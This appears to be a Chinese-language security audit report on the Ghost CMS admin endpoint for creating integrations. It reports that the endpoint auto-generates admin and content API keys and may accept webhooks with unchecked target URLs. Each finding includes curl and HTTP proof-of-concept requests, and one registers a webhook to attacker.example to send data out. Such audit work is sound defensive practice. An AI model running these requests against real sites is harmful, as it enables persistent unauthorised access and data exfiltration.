# 接口审计报告

## 1. 审计入口
- 审计函数：`api.integrations.add`
- 路由/URL：`POST /ghost/api/admin/integrations`
- 文件位置：`ghost/core/core/server/web/api/endpoints/admin/routes.js:70`
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `name` | `data.name` | 字符串 | 是 | 必填 |
| 请求体 | `icon_image` | `data.icon_image` | URL/路径字符串 | 是 | 可选 |
| 请求体 | `description` | `data.description` | 字符串 | 是 | 可选 |
| 请求体 | `webhooks` | `data.webhooks` | 数组 | 是 | 可选，可能包含 `target_url` |
| 查询参数 | `include` | `frame.options.include` | 字符串 | 是 | `api_keys`,`webhooks` |
| 请求头 | `Authorization` | 管理鉴权链 | `Ghost <jwt>` | 是 | token 或 session |

## 3. 数据流分析
1. 路由定义于 `routes.js:70`：`router.post('/integrations', mw.authAdminApi, http(api.integrations.add))`。
2. `mw.authAdminApi` 会阻止 integration token 调用 `integrations` 资源。
3. endpoint 见 `ghost/core/core/server/api/endpoints/integrations.js`：
   - 要求 `name`
   - 自动补充两把 key：`{type:'content'}` 与 `{type:'admin'}`
   - 调用 `models.Integration.add(dataWithApiKeys, options)`
4. 这意味着成功创建一个 integration 时，系统会同时生成 content/admin 两类 API key。
5. 若请求体包含 `webhooks`，这些 webhook 配置也可能一并被创建，后续触发外联回调。

## 4. 漏洞列表

### 漏洞 1: 创建 integration 会自动生成 admin/content key，属于高价值权限扩张操作
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  此接口不是传统输入型漏洞，但它是一条明确的权限放大路径：一旦攻击者具备可调用该接口的后台能力，就能直接创建新的 integration 并获得新的 admin/content key。若再配合 webhook 配置，可立即建立持久化控制通道。
- 漏洞触发数据流：
  `POST /ghost/api/admin/integrations` -> `api.integrations.add` -> `dataWithApiKeys = {api_keys:[content,admin], ...data}` -> `models.Integration.add(...)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/integrations HTTP/1.1
Host: target
Authorization: Ghost <staff-or-admin-token>
Content-Type: application/json

{
  "integrations": [{
    "name": "persist-channel",
    "description": "created by attacker"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s -X POST \
  -H 'Authorization: Ghost <staff-or-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"integrations":[{"name":"persist-channel","description":"created by attacker"}]}' \
  https://target/ghost/api/admin/integrations
```
- 影响：
  攻击者可把一次后台入侵转化为可长期复用的 API 凭据。
- 利用前提：
  需要后台身份。
- 现有防护：
  后台鉴权与权限系统。
- 绕过/失败原因分析：
  不需要绕过；这是运维级高敏能力。

### 漏洞 2: 若创建时允许附带 `webhooks`，可同步建立外联回调面
- 结论：待验证
- 漏洞等级：中
- 漏洞原理：
  endpoint 允许 `webhooks` 字段进入 `models.Integration.add()`。若模型层不对 `target_url` 做严格校验，则新 integration 可能在创建时直接附带 webhook，形成存储型 SSRF / 数据外发面。
- 漏洞触发数据流：
  `data.webhooks` -> `api.integrations.add` -> `models.Integration.add(...)` -> 持久化 webhook -> 后续事件触发外联
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/integrations HTTP/1.1
Host: target
Content-Type: application/json

{
  "integrations": [{
    "name": "poc",
    "webhooks": [{
      "event": "post.published",
      "target_url": "https://attacker.example/hook"
    }]
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s -X POST \
  -H 'Authorization: Ghost <admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"integrations":[{"name":"poc","webhooks":[{"event":"post.published","target_url":"https://attacker.example/hook"}]}]}' \
  https://target/ghost/api/admin/integrations
```
- 影响：
  可在创建 integration 的同时建立后续外联通道。
- 利用前提：
  需要后台身份。
- 现有防护：
  尚未在当前调用链中看到 target_url 白名单。
- 绕过/失败原因分析：
  需结合 IntegrationModel / WebhookModel 运行态验证。

## 5. 待验证点
- 创建 integration 的响应是否直接返回新生成的 admin/content key 明文。
- `webhooks` 创建路径是否允许任意 `target_url`。

## 6. 结论
这是一个高敏管理能力入口，关键风险不是注入，而是“可直接创建新的 API 身份和持久化控制面”。
